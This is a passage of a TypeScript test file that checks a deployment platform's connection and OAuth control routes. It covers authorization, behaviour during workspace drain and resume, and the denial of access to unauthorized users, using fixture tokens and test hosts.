import { expect, test } from "bun:test";

import { ACCOUNT_SESSION_COOKIE_NAME } from "../../../../accounts/service/src/account-session.ts";
import { oidcClientActivationDigest } from "../../../../accounts/service/src/oidc-activation.ts";
import { validateOidcLiveGrant } from "../../../../accounts/service/src/oidc-live-grant.ts";
import {
  handleControlRoute,
  type ControlPlaneOperations,
} from "../../../../accounts/service/src/control-routes.ts";
import { InMemoryAccountsStore } from "../../../../accounts/service/src/store.ts";
import type { TakosumiSubject } from "@takosjp/takosumi-accounts-contract";
import { createTakosumiService } from "../../../../core/bootstrap.ts";
import { D1AppOwnershipStore, type AppOwnershipStore } from "../../../../core/domains/app-ownership/store.ts";
import { createConnectionOAuthHelpers } from "../../../../core/api/connection_oauth_helpers.ts";
import { StaticSecretConnectionVault } from "../../../../core/adapters/vault/mod.ts";
import { PartitionedSecretBoundaryCrypto } from "../../../../core/adapters/secret-store/memory.ts";
import { OpenTofuControllerError } from "../../../../core/domains/deploy-control/errors.ts";
import {
  capsuleInstallConfigReAdoptionAuthoritySnapshot,
  hasValidDerivedTargetSeal,
  sealInstallConfigSuccessor,
} from "../../../../accounts/service/src/control/install-config-re-adoptions.ts";
import type { CapsuleConfigurationPlanResponse } from "takosumi-contract";
import type { CapsuleAppResponse } from "takosumi-contract/capsules";
import type {
  RepositoryInstallUxInput,
  RepositoryManifestDocument,
} from "takosumi-contract/repository-manifest";
import type {
  RepositoryModuleRootProviderRequirement,
  SourceSnapshot,
} from "takosumi-contract/sources";
import type {
  InstallConfig,
  SourceBuildConfig,
} from "takosumi-contract/install-configs";
import { normalizeInstallConfigSourceUrl } from "takosumi-contract/install-configs";
import type { JsonValue } from "takosumi-contract/types";
import type {
  OpenTofuApplyJob,
  OpenTofuApplyResult,
  OpenTofuCapsuleSourceFilesJob,
  OpenTofuDestroyJob,
  OpenTofuPlanJob,
  OpenTofuPlanResult,
  OpenTofuRunner,
  OpenTofuStableSourceTagResolutionJob,
} from "../../../../core/domains/deploy-control/mod.ts";
import { applyExpectedGuardFromPlanRun } from "../../../../core/domains/deploy-control/mod.ts";
import {
  InMemoryCapsuleCoordination,
  type CapsuleCoordination,
} from "../../../../core/domains/deploy-control/capsule_lease.ts";
import {
  capsuleApplyRunAdmissionFence,
  InMemoryOpenTofuControlStore,
  planRunExecutionInputsDigestMaterial,
  type OpenTofuControlStore,
} from "../../../../core/domains/deploy-control/store.ts";
import { ObjectKeyArtifactReferenceAllocator } from "../../../../core/adapters/storage/artifact-references.ts";
import { applyWorkspacePolicyBake, planWorkspacePolicyBake } from "../../../../core/domains/deploy-control/workspace_policy_bake.ts";
import {
  GIT_REVISION_PREPARATION_STALL_AFTER_MS,
  type StoredGitInstallPlan,
} from "../../../../core/domains/install-plans/store.ts";
import { stableJsonDigest } from "../../../../core/adapters/source/digest.ts";
import {
  createCloudflareD1OpenTofuControlStore,
  ensureD1OpenTofuLedgerSchema,
} from "../../../../worker/src/d1_opentofu_store.ts";
import {
  acquireControlD1MaintenanceFence,
  releaseControlD1MaintenanceFence,
} from "../../../../worker/src/d1_schema_maintenance.ts";
import {
  DEFAULT_CAPSULE_INSTALL_CONFIG_ID,
  defaultCapsuleInstallConfig,
} from "../../../../core/domains/capsules/default_install_config.ts";
import {
  fakeProviderVault,
  FIXTURE_ARCHIVE_DIGEST,
  FIXTURE_CLOUDFLARE_MIRROR_EVIDENCE,
  FIXTURE_CLOUDFLARE_PROVIDER,
  FIXTURE_EXECUTION_EVIDENCE_AUTHORITY,
  fixtureExecutionEvidence,
  seedCapsuleModel,
  seedProviderConnections,
} from "../../../helpers/deploy-control/model_fixture.ts";
import { SqliteFakeD1 } from "../../../helpers/deploy-control/sqlite_fake_d1.ts";
import type {
  Output,
} from "takosumi-contract/outputs";
import type {
  StateVersion,
} from "takosumi-contract/state-versions";
import type {
  ApplyRun,
  PlanRun,
} from "@takosumi/internal/deploy-control-api";
import { REFERENCE_CREDENTIAL_RECIPE_COMPOSITION } from "../../../../providers/registry.ts";

const ORIGIN = "https://app.takosumi.test";
const PLAN_DIGEST =
  "sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
const LOCK_DIGEST =
  "sha256:abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789";
const STATE_DIGEST =
  "sha256:fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210";

function repositoryModules(
  paths: readonly string[],
  rootProviderRequirements: readonly RepositoryModuleRootProviderRequirement[] = [],
): NonNullable<SourceSnapshot["repositoryModules"]> {
  return {
    status: "ready",
    scopePath: ".",
    modules: paths.map((path) => ({
      path,
      providerPackages: [],
      rootProviderRequirements,
    })),
  };
}

const REPOSITORY_INTERFACE_MANIFEST = {
  apiVersion: "takosumi.com/v2.1",
  kind: "Repository",
  install: {
    modules: {
      ".": {
        inputs: [],
        interfaces: [
          {
            key: "launcher",
            name: "app.launcher",
            spec: {
              type: "interface.ui.surface",
              version: "1",
              document: {
                display: { title: "Open app" },
                launcher: true,
              },
              inputs: {
                url: {
                  source: "output",
                  outputName: "launch_url",
                  outputType: "url",
                },
              },
              access: {
                visibility: "workspace",
                resourceUriInput: "url",
              },
            },
            bindingRequests: [
              {
                key: "installer",
                subject: { source: "installing_principal" },
                permissions: ["ui.open"],
                delivery: { type: "none" },
              },
            ],
          },
          {
            key: "unbound-status",
            name: "app.unbound-status",
            spec: {
              type: "example.status",
              version: "1",
              document: { purpose: "binding-negative-control" },
              inputs: {
                state: { source: "literal", value: "available" },
              },
              access: { visibility: "workspace" },
            },
          },
        ],
      },
    },
  },
} satisfies RepositoryManifestDocument;

interface RecordingRunner extends OpenTofuRunner {
  readonly planJobs: OpenTofuPlanJob[];
  readonly applyJobs: OpenTofuApplyJob[];
  readonly destroyJobs: OpenTofuDestroyJob[];
  readonly stableTagJobs: OpenTofuStableSourceTagResolutionJob[];
  readonly capsuleSourceFileJobs: OpenTofuCapsuleSourceFilesJob[];
}

function recordingRunner(
  planResult: Partial<OpenTofuPlanResult> = {},
): RecordingRunner {
  const planJobs: OpenTofuPlanJob[] = [];
  const applyJobs: OpenTofuApplyJob[] = [];
  const destroyJobs: OpenTofuDestroyJob[] = [];
  const stableTagJobs: OpenTofuStableSourceTagResolutionJob[] = [];
  const capsuleSourceFileJobs: OpenTofuCapsuleSourceFilesJob[] = [];
  return {
    planJobs,
    applyJobs,
    destroyJobs,
    stableTagJobs,
    capsuleSourceFileJobs,
    plan: (job) => {
      planJobs.push(job);
      return Promise.resolve({
        planDigest: PLAN_DIGEST,
        planArtifact: {
          kind: "runner-local",
          ref: "runner-local://plan/tfplan",
          digest: PLAN_DIGEST,
          contentType: "application/vnd.opentofu.plan",
        },
        providerLockDigest: LOCK_DIGEST,
        requiredProviders: [FIXTURE_CLOUDFLARE_PROVIDER],
        providerInstallation: [FIXTURE_CLOUDFLARE_MIRROR_EVIDENCE],
        planResourceChanges: [],
        ...planResult,
      });
    },
    apply: (job) => {
      applyJobs.push(job);
      return Promise.resolve({
        outputs: {
          launch_url: {
            sensitive: false,
            value: "https://hello.takosumi.test",
          },
          admin_token: { sensitive: true, value: "secret-output-token" },
        } as never,
        stateDigest: STATE_DIGEST,
        rawOutputRef: job.rawOutputRef,
        providerInstallation: [FIXTURE_CLOUDFLARE_MIRROR_EVIDENCE],
        executionEvidence: fixtureExecutionEvidence(job, "apply"),
      });
    },
    destroy: (job) => {
      destroyJobs.push(job);
      return Promise.resolve({
        providerInstallation: [FIXTURE_CLOUDFLARE_MIRROR_EVIDENCE],
        executionEvidence: fixtureExecutionEvidence(job, "destroy"),
      });
    },
    readCapsuleSourceFiles: (job) => {
      capsuleSourceFileJobs.push(job);
      return Promise.resolve([
        {
          path: "main.tf",
          text: `
terraform {
  required_providers {
    cloudflare = {
      source = "cloudflare/cloudflare"
    }
  }
}

resource "cloudflare_workers_script" "app" {
  account_id  = "fixture-account"
  script_name = "fixture-app"
  content     = "export default { fetch() { return new Response('ok') } }"
}

output "launch_url" {
  value = "https://hello.takosumi.test"
}
`,
        },
      ]);
    },
    resolveStableSourceTag: (job) => {
      stableTagJobs.push(job);
      return Promise.resolve({
        tag: "v2.4.0",
        commit: "1234567890abcdef1234567890abcdef12345678",
      });
    },
  };
}

function seedSession(
  store: InMemoryAccountsStore,
  subject = "user_test",
): string {
  const now = Date.now();
  store.saveAccount({
    subject,
    email: "user_test@example.test",
    displayName: "Route E2E User",
    createdAt: now,
    updatedAt: now,
  });
  const sessionId = `sess_real_operations_e2e_${subject}`;
  store.saveAccountSession({
    sessionId,
    subject,
    createdAt: now,
    expiresAt: now + 60_000,
  });
  return `${ACCOUNT_SESSION_COOKIE_NAME}=${sessionId}`;
}

function request(
  method: string,
  path: string,
  init: {
    readonly cookie?: string;
    readonly body?: unknown;
    readonly rawBody?: string;
    readonly headers?: Readonly<Record<string, string>>;
  } = {},
): { readonly request: Request; readonly url: URL } {
  const url = new URL(`${ORIGIN}${path}`);
  const headers: Record<string, string> = { ...init.headers };
  if (init.cookie) headers.cookie = init.cookie;
  const body = init.rawBody ??
    (init.body !== undefined ? JSON.stringify(init.body) : undefined);
  if (body !== undefined) headers["content-type"] = "application/json";
  return {
    request: new Request(url, {
      method,
      headers,
      ...(body !== undefined ? { body } : {}),
    }),
    url,
  };
}

async function controlJson<T>(
  input: {
    readonly operations: ControlPlaneOperations;
    readonly store: InMemoryAccountsStore;
    readonly cookie: string;
    readonly method: string;
    readonly path: string;
    readonly body?: unknown;
    readonly rawBody?: string;
    readonly headers?: Readonly<Record<string, string>>;
  },
  expectedStatus: number,
): Promise<T> {
  const built = request(input.method, input.path, {
    cookie: input.cookie,
    ...(input.body !== undefined ? { body: input.body } : {}),
    ...(input.rawBody !== undefined ? { rawBody: input.rawBody } : {}),
    ...(input.headers ? { headers: input.headers } : {}),
  });
  const response = await handleControlRoute({
    request: built.request,
    url: built.url,
    store: input.store,
    operations: input.operations,
  });
  expect(response).toBeDefined();
  if (response!.status !== expectedStatus) {
    const failureText = await response!.clone().text();
    throw new Error(
      `${input.method} ${input.path} expected ${expectedStatus}, got ${response!.status}: ${failureText}`,
    );
  }
  expect(response!.headers.get("server-timing")).toContain("tk_control_auth");
  expect(response!.headers.get("server-timing")).toContain(
    "tk_control_dispatch",
  );
  return (await response!.json()) as T;
}

async function createInitialAuthorityFixture(input: {
  readonly operations: ControlPlaneOperations;
  readonly workspaceId: string;
  readonly sourceId: string;
  readonly installConfig: InstallConfig;
  readonly name: string;
  readonly environment?: string;
  readonly installingPrincipalId?: string;
}) {
  const suffix = crypto.randomUUID().replaceAll("-", "").slice(0, 16);
  const now = new Date().toISOString();
  return (
    await input.operations.capsules.createCapsuleInitialAuthority({
      capsuleId: `cap_${suffix}`,
      providerBindingSetId: `ipcset_${suffix}`,
      workspaceId: input.workspaceId,
      name: input.name,
      environment: input.environment ?? "production",
      sourceId: input.sourceId,
      installingPrincipalId: input.installingPrincipalId ?? "user_test",
      installConfig: {
        ...input.installConfig,
        id: `icfg_${suffix}`,
        workspaceId: input.workspaceId,
        createdAt: now,
        updatedAt: now,
      },
      providerBindings: [],
    })
  ).capsule;
}

async function createConnectionItemFixture(suffix: string) {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const database = new SqliteFakeD1();
  await ensureD1OpenTofuLedgerSchema(database);
  const deployStore = createCloudflareD1OpenTofuControlStore(database);
  const workspaceId = `ws_account_connection_item_${suffix}`;
  const connectionId = `conn_account_connection_item_${suffix}`;
  await deployStore.putWorkspace({
    id: workspaceId,
    handle: `account-connection-item-${suffix}`,
    displayName: "Account Connection Item",
    type: "personal",
    ownerUserId: "user_test",
    createdAt: "2026-09-10T00:00:00.000Z",
    updatedAt: "2026-09-10T00:00:00.000Z",
  });
  const vault = new StaticSecretConnectionVault({
    store: deployStore,
    crypto: new PartitionedSecretBoundaryCrypto({
      globalPassphrase: `account-connection-item-${suffix}-passphrase-0123456789`,
    }),
    now: () => new Date("2026-09-10T00:00:00.000Z"),
    newId: () => connectionId,
    credentialRecipeResolver: (id) =>
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.credentialRecipes.find(
        (recipe) => recipe.id === id,
      ),
    credentialDrivers:
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.credentialRecipeDrivers,
    sourceCredentialDrivers:
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.sourceCredentialDrivers,
  });
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    appOwnershipStore: new D1AppOwnershipStore(database, deployStore),
    opentofuConnectionVault: vault,
    ...REFERENCE_CREDENTIAL_RECIPE_COMPOSITION,
  });
  const authority = {
    workspaceId,
    managementState: "active" as const,
    managementEpoch: 1,
  };
  await operations.createConnection(
    {
      workspaceId,
      provider: "registry.opentofu.org/vercel/vercel",
      credentialRecipe: {
        id: "generic-env",
        authMode: "env",
        secretPartition: "provider-credentials",
      },
      scope: "workspace",
      displayName: "Account Connection Item",
      values: { VERCEL_API_TOKEN: "connection-item-token" },
    },
    authority,
    null,
  );
  return {
    accountStore,
    cookie,
    database,
    deployStore,
    operations,
    workspaceId,
    connectionId,
  };
}

/**
 * Drains and resumes the Workspace right after the route captured its
 * management tuple, i.e. while the request is still authorizing. The route
 * must keep using the captured tuple (TASK-0118 P9.1-d made the connection
 * owner the authority, so authorization no longer reads the Workspace).
 */
async function drainAndResumeDuringWorkspaceAuthorization(input: {
  readonly fixture: Awaited<ReturnType<typeof createConnectionItemFixture>>;
}): Promise<() => void> {
  const { fixture } = input;
  const originalCapture = fixture.operations.workspaces.captureManagementAuthority.bind(
    fixture.operations.workspaces,
  );
  let interleaved = false;
  fixture.operations.workspaces.captureManagementAuthority = async (workspaceId) => {
    const captured = await originalCapture(workspaceId);
    if (!interleaved && workspaceId === fixture.workspaceId) {
      interleaved = true;
      const active = await fixture.deployStore.getWorkspaceManagement(
        fixture.workspaceId,
      );
      expect(active).toEqual({
        workspaceId: fixture.workspaceId,
        managementState: "active",
        managementEpoch: 1,
      });
      expect(
        await fixture.deployStore.beginWorkspaceDraining(
          fixture.workspaceId,
          active!,
        ),
      ).toMatchObject({ status: "started" });
      const resumed = await fixture.database
        .prepare(
          "update workspaces set management_state = 'active', management_epoch = 3 where id = ? and management_state = 'draining'",
        )
        .bind(fixture.workspaceId)
        .run();
      expect(resumed.meta?.changes).toBe(1);
    }
    return captured;
  };
  return () => {
    fixture.operations.workspaces.captureManagementAuthority = originalCapture;
  };
}

test("account connection item test and revoke retain their original Workspace authority", async () => {
  for (const operation of ["test", "revoke"] as const) {
    const fixture = await createConnectionItemFixture(`race-${operation}`);
    const restore = await drainAndResumeDuringWorkspaceAuthorization({
      fixture,
    });
    let response: Response | undefined;
    try {
      const built = request(
        "POST",
        `/api/v1/connections/${fixture.connectionId}/${operation}`,
        { cookie: fixture.cookie },
      );
      response = await handleControlRoute({
        request: built.request,
        url: built.url,
        store: fixture.accountStore,
        operations: fixture.operations,
      });
    } finally {
      restore();
    }
    expect(response?.status).toBe(409);
    expect(await response?.json()).toMatchObject({
      error: {
        code: "failed_precondition",
        details: { reason: "workspace_management_admission_conflict" },
      },
    });
    expect(await fixture.deployStore.listConnections(fixture.workspaceId)).toHaveLength(1);
    expect(await fixture.deployStore.getSecretBlob(fixture.connectionId)).toBeDefined();
    expect(await fixture.deployStore.getWorkspaceManagement(fixture.workspaceId)).toEqual({
      workspaceId: fixture.workspaceId,
      managementState: "active",
      managementEpoch: 3,
    });
  }
});

test("account connection item test and revoke succeed for an active Workspace", async () => {
  for (const operation of ["test", "revoke"] as const) {
    const fixture = await createConnectionItemFixture(`active-${operation}`);
    const built = request(
      "POST",
      `/api/v1/connections/${fixture.connectionId}/${operation}`,
      { cookie: fixture.cookie },
    );
    const response = await handleControlRoute({
      request: built.request,
      url: built.url,
      store: fixture.accountStore,
      operations: fixture.operations,
    });
    if (operation === "test") {
      expect(response?.status).toBe(200);
      expect(await response?.json()).toEqual({ status: "verified" });
      expect(await fixture.deployStore.getConnection(fixture.connectionId)).toMatchObject({
        status: "verified",
      });
      expect(await fixture.deployStore.getSecretBlob(fixture.connectionId)).toBeDefined();
    } else {
      expect(response?.status).toBe(204);
      expect(await fixture.deployStore.getConnection(fixture.connectionId)).toBeUndefined();
      expect(await fixture.deployStore.getSecretBlob(fixture.connectionId)).toBeUndefined();
    }
  }
});

test("account Connection writes reject Workspace admins before any D1 mutation batch", async () => {
  for (const operation of ["register", "test", "revoke"] as const) {
    const fixture = await createConnectionItemFixture(`actor-revocation-${operation}`);
    await fixture.operations.revokeConnection(fixture.connectionId, undefined, null);
    const workspace = await fixture.deployStore.getWorkspace(fixture.workspaceId);
    if (!workspace) throw new Error("fixture Workspace is missing");
    await fixture.deployStore.putWorkspace({ ...workspace, ownerUserId: "namespace_owner" });
    // The connection is the namespace owner's (TASK-0118 P9.1-d: the
    // connection owner, not the Workspace, decides test and revoke).
    if (operation !== "register") {
      await fixture.operations.createConnection({
        workspaceId: fixture.workspaceId, provider: "registry.opentofu.org/vercel/vercel",
        credentialRecipe: { id: "generic-env", authMode: "env", secretPartition: "provider-credentials" },
        scope: "workspace", displayName: "Account Connection Item", values: { VERCEL_API_TOKEN: "connection-item-token" },
      }, { workspaceId: fixture.workspaceId, managementState: "active", managementEpoch: 1 }, null);
      expect((await fixture.deployStore.getConnection(fixture.connectionId))?.ownerAccountId).toBe("namespace_owner");
    }
    const originalConnection = await fixture.deployStore.getConnection(fixture.connectionId);
    const originalBlob = await fixture.deployStore.getSecretBlob(fixture.connectionId);
    const member = {
      id: "member_connection_actor", workspaceId: fixture.workspaceId, accountId: "user_test",
      roles: ["admin"] as const, status: "active" as const,
      createdAt: "2026-09-10T00:00:00.000Z", updatedAt: "2026-09-10T00:00:00.000Z",
    };
    await fixture.deployStore.putWorkspaceMember(member);
    const originalBatch = fixture.database.batch.bind(fixture.database);
    let batchCalls = 0;
    fixture.database.batch = async <T>(statements: Parameters<SqliteFakeD1["batch"]>[0]) => {
      batchCalls += 1;
      return await originalBatch<T>(statements);
    };
    let response: Response | undefined;
    try {
      const built = request("POST", operation === "register" ? "/api/v1/connections"
        : `/api/v1/connections/${fixture.connectionId}/${operation}`, {
        cookie: fixture.cookie,
        body: {
          workspaceId: fixture.workspaceId, provider: "registry.opentofu.org/vercel/vercel",
          credentialRecipe: { id: "generic-env", authMode: "env", secretPartition: "provider-credentials" },
          values: { VERCEL_API_TOKEN: "must-not-survive-actor-revocation" },
        },
      });
      response = await handleControlRoute({
        request: built.request, url: built.url, store: fixture.accountStore, operations: fixture.operations,
      });
    } finally {
      fixture.database.batch = originalBatch;
    }
    expect(batchCalls, operation).toBe(0);
    expect(response?.status).toBe(operation === "register" ? 403 : 404);
    expect(await response?.json()).toMatchObject({ error: {
      code: operation === "register" ? "app_owner_only" : "connection_not_found",
    } });
    expect(await fixture.deployStore.getWorkspaceMember(fixture.workspaceId, member.accountId))
      .toMatchObject({ status: "active", roles: ["admin"] });
    expect(await fixture.deployStore.getConnection(fixture.connectionId)).toEqual(originalConnection);
    expect(await fixture.deployStore.getSecretBlob(fixture.connectionId)).toEqual(originalBlob);
    expect(await fixture.deployStore.getWorkspaceManagement(fixture.workspaceId)).toEqual({
      workspaceId: fixture.workspaceId, managementState: "active", managementEpoch: 1,
    });
  }
});

test("unauthorized account connection item test and revoke remain a non-disclosing 404", async () => {
  for (const operation of ["test", "revoke"] as const) {
    const fixture = await createConnectionItemFixture(`unauthorized-${operation}`);
    const intruderCookie = seedSession(fixture.accountStore, "intruder");
    const restore = await drainAndResumeDuringWorkspaceAuthorization({
      fixture,
    });
    let response: Response | undefined;
    try {
      const built = request(
        "POST",
        `/api/v1/connections/${fixture.connectionId}/${operation}`,
        { cookie: intruderCookie },
      );
      response = await handleControlRoute({
        request: built.request,
        url: built.url,
        store: fixture.accountStore,
        operations: fixture.operations,
      });
    } finally {
      restore();
    }
    expect(response?.status).toBe(404);
    expect(await response?.json()).toMatchObject({
      error: { code: "connection_not_found" },
    });
    expect(await fixture.deployStore.listConnections(fixture.workspaceId)).toHaveLength(1);
    expect(await fixture.deployStore.getSecretBlob(fixture.connectionId)).toBeDefined();
  }
});

test("account public generic-env registration retains the original Workspace authority across drain and resume", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const database = new SqliteFakeD1();
  await ensureD1OpenTofuLedgerSchema(database);
  const deployStore = createCloudflareD1OpenTofuControlStore(database);
  const workspaceId = "ws_account_connection_epoch";
  const connectionId = "conn_account_connection_epoch";
  await deployStore.putWorkspace({
    id: workspaceId,
    handle: "account-connection-epoch",
    displayName: "Account Connection Epoch",
    type: "personal",
    ownerUserId: "user_test",
    createdAt: "2026-09-10T00:00:00.000Z",
    updatedAt: "2026-09-10T00:00:00.000Z",
  });
  const vault = new StaticSecretConnectionVault({
    store: deployStore,
    crypto: new PartitionedSecretBoundaryCrypto({
      globalPassphrase: "account-connection-epoch-passphrase-0123456789",
    }),
    now: () => new Date("2026-09-10T00:00:00.000Z"),
    newId: () => connectionId,
    credentialRecipeResolver: (id) =>
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.credentialRecipes.find(
        (recipe) => recipe.id === id,
      ),
    credentialDrivers:
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.credentialRecipeDrivers,
    sourceCredentialDrivers:
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.sourceCredentialDrivers,
  });
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    appOwnershipStore: new D1AppOwnershipStore(database, deployStore),
    opentofuConnectionVault: vault,
    ...REFERENCE_CREDENTIAL_RECIPE_COMPOSITION,
  });

  const originalGetWorkspace = operations.workspaces.getWorkspace.bind(
    operations.workspaces,
  );
  let interleaved = false;
  operations.workspaces.getWorkspace = async (id) => {
    const workspace = await originalGetWorkspace(id);
    if (!interleaved && id === workspaceId) {
      interleaved = true;
      const active = await deployStore.getWorkspaceManagement(workspaceId);
      expect(active).toEqual({
        workspaceId,
        managementState: "active",
        managementEpoch: 1,
      });
      expect(
        await deployStore.beginWorkspaceDraining(workspaceId, {
          workspaceId,
          managementState: "active",
          managementEpoch: 1,
        }),
      ).toMatchObject({ status: "started" });
      const resumed = await database.prepare(
        "update workspaces set management_state = 'active', management_epoch = 3 where id = ? and management_state = 'draining'",
      ).bind(workspaceId).run();
      expect(resumed.meta?.changes).toBe(1);
    }
    return workspace;
  };
  try {
    const built = request("POST", "/api/v1/connections", {
      cookie,
      body: {
        workspaceId,
        provider: "registry.opentofu.org/vercel/vercel",
        credentialRecipe: {
          id: "generic-env",
          authMode: "env",
          secretPartition: "provider-credentials",
        },
        displayName: "Account connection epoch",
        values: { VERCEL_API_TOKEN: "must-not-persist" },
      },
    });
    const response = await handleControlRoute({
      request: built.request,
      url: built.url,
      store: accountStore,
      operations,
    });
    expect(response?.status).toBe(409);
    expect(await response?.json()).toMatchObject({
      error: {
        code: "failed_precondition",
        details: { reason: "workspace_management_admission_conflict" },
      },
    });
  } finally {
    operations.workspaces.getWorkspace = originalGetWorkspace;
  }
  expect(interleaved).toBe(true);
  expect(await deployStore.listConnections(workspaceId)).toEqual([]);
  expect(await deployStore.getSecretBlob(connectionId)).toBeUndefined();
  expect(await deployStore.getWorkspaceManagement(workspaceId)).toEqual({
    workspaceId,
    managementState: "active",
    managementEpoch: 3,
  });
});

// TASK-0118 P9.1-d: OAuth states carry no Workspace. A legacy start that names
// a Workspace asks for a Workspace-scoped connection, which is recorded in the
// initiator's own namespace (never the named Workspace) under that namespace's
// management fence as it is when the callback writes.
test("account OAuth state carries no Workspace and a Workspace-scoped connection lands in the initiator's namespace", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const database = new SqliteFakeD1();
  await ensureD1OpenTofuLedgerSchema(database);
  const deployStore = createCloudflareD1OpenTofuControlStore(database);
  const workspaceId = "ws_account_oauth_epoch";
  const connectionId = "conn_account_oauth_epoch";
  await deployStore.putWorkspace({
    id: workspaceId,
    handle: "account-oauth-epoch",
    displayName: "Account OAuth Epoch",
    type: "personal",
    ownerUserId: "user_test",
    createdAt: "2026-09-10T00:00:00.000Z",
    updatedAt: "2026-09-10T00:00:00.000Z",
  });
  const crypto = new PartitionedSecretBoundaryCrypto({
    globalPassphrase: "account-oauth-epoch-passphrase-0123456789",
  });
  const vault = new StaticSecretConnectionVault({
    store: deployStore,
    crypto,
    now: () => new Date("2026-09-10T00:00:00.000Z"),
    newId: () => connectionId,
    credentialRecipeResolver: (id) =>
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.credentialRecipes.find(
        (recipe) => recipe.id === id,
      ),
    credentialDrivers:
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.credentialRecipeDrivers,
    sourceCredentialDrivers:
      REFERENCE_CREDENTIAL_RECIPE_COMPOSITION.sourceCredentialDrivers,
  });
  let exchangeCalls = 0;
  const oauthHelpers = createConnectionOAuthHelpers(
    {
      stateSecret: "account-oauth-state-secret",
      descriptors: [
        {
          id: "fixture",
          providerSource: "registry.opentofu.org/vercel/vercel",
          credentialRecipe: {
            id: "generic-env",
            authMode: "env",
            secretPartition: "provider-credentials",
          },
          clientId: "fixture-client",
          authorizationUrl: "https://provider.example.test/authorize",
          tokenUrl: "https://provider.example.test/token",
          redirectUri: "https://app.takosumi.test/api/v1/connections/oauth/fixture/callback",
          scopes: ["connections:write"],
          mapTokenResponse: ({ tokenResponse }) => ({
            VERCEL_API_TOKEN: String(tokenResponse.access_token ?? ""),
          }),
        },
      ],
    },
    (async () => {
      exchangeCalls += 1;
      const active = await deployStore.getWorkspaceManagement(workspaceId);
      expect(active).toEqual({
        workspaceId,
        managementState: "active",
        managementEpoch: 1,
      });
      expect(
        await deployStore.beginWorkspaceDraining(workspaceId, {
          workspaceId,
          managementState: "active",
          managementEpoch: 1,
        }),
      ).toMatchObject({ status: "started" });
      const resumed = await database.prepare(
        "update workspaces set management_state = 'active', management_epoch = 3 where id = ? and management_state = 'draining'",
      ).bind(workspaceId).run();
      expect(resumed.meta?.changes).toBe(1);
      return Response.json({ access_token: "oauth-must-not-persist" });
    }) as typeof fetch,
  );
  if (!oauthHelpers?.fixture) throw new Error("fixture OAuth helper is missing");
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    appOwnershipStore: new D1AppOwnershipStore(database, deployStore),
    opentofuConnectionVault: vault,
    connectionOAuthHelpers: oauthHelpers,
    ...REFERENCE_CREDENTIAL_RECIPE_COMPOSITION,
  });

  // Someone else's Workspace, named by the legacy request; never read or used.
  const namedWorkspaceId = "ws_account_oauth_named_elsewhere";
  await deployStore.putWorkspace({
    id: namedWorkspaceId,
    handle: "account-oauth-named-elsewhere",
    displayName: "Named elsewhere",
    type: "organization",
    ownerUserId: "someone_else",
    createdAt: "2026-09-10T00:00:00.000Z",
    updatedAt: "2026-09-10T00:00:00.000Z",
  });
  const startRequest = request("POST", "/api/v1/connections/oauth/fixture/start", {
    cookie,
    body: { workspaceId: namedWorkspaceId, displayName: "Account OAuth Epoch" },
  });
  const startedResponse = await handleControlRoute({
    request: startRequest.request,
    url: startRequest.url,
    store: accountStore,
    operations,
  });
  expect(startedResponse?.status).toBe(200);
  const started = (await startedResponse?.json()) as { readonly state: string };
  expect(started.state).toContain(".");
  const signed = JSON.parse(Buffer.from(started.state.split(".")[0]!, "base64url").toString("utf8"));
  expect(signed.body).toMatchObject({ scope: "workspace", ownerAccountId: "user_test", subject: "user_test" });
  expect(signed.body.workspaceId).toBeUndefined();
  expect(signed.expectedWorkspaceManagementAuthority).toBeUndefined();
  expect(JSON.stringify(signed)).not.toContain("ws_");

  const callbackRequest = request(
    "GET",
    `/api/v1/connections/oauth/fixture/callback?code=fixture-code&state=${encodeURIComponent(started.state)}`,
  );
  const callbackResponse = await handleControlRoute({
    request: callbackRequest.request,
    url: callbackRequest.url,
    store: accountStore,
    operations,
  });
  expect(callbackResponse?.status).toBe(303);
  expect(callbackResponse?.headers.get("location")).toContain("connected=1");
  expect(exchangeCalls).toBe(1);
  expect(await deployStore.listConnections(namedWorkspaceId)).toEqual([]);
  expect(await deployStore.getConnection(connectionId)).toMatchObject({
    workspaceId, scope: "workspace", ownerAccountId: "user_test",
  });
  expect(await deployStore.getSecretBlob(connectionId)).toBeDefined();
  expect(await deployStore.getWorkspaceManagement(workspaceId)).toEqual({
    workspaceId,
    managementState: "active",
    managementEpoch: 3,
  });
});

for (const pauseBeforeVerification of [false, true]) {
test(pauseBeforeVerification
  ? "account OAuth follow-up verification retains its signed original epoch after registration"
  : "account OAuth registration succeeds when the captured Workspace remains active", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const database = new SqliteFakeD1();
  await ensureD1OpenTofuLedgerSchema(database);
  const deployStore = createCloudflareD1OpenTofuControlStore(database);
  const workspaceId = "ws_account_oauth_normal";
  const connectionId = "conn_account_oauth_normal";
  await deployStore.putWorkspace({
    id: workspaceId,
    handle: "account-oauth-normal",
    displayName: "Account OAuth Normal",
    type: "personal",
    ownerUserId: "user_test",
    createdAt: "2026-09-10T00:00:00.000Z",
    updatedAt: "2026-09-10T00:00:00.000Z",
  });
  const vault = new StaticSecretConnectionVault({
    store: deployStore,
    crypto: new PartitionedSecretBoundaryCrypto({
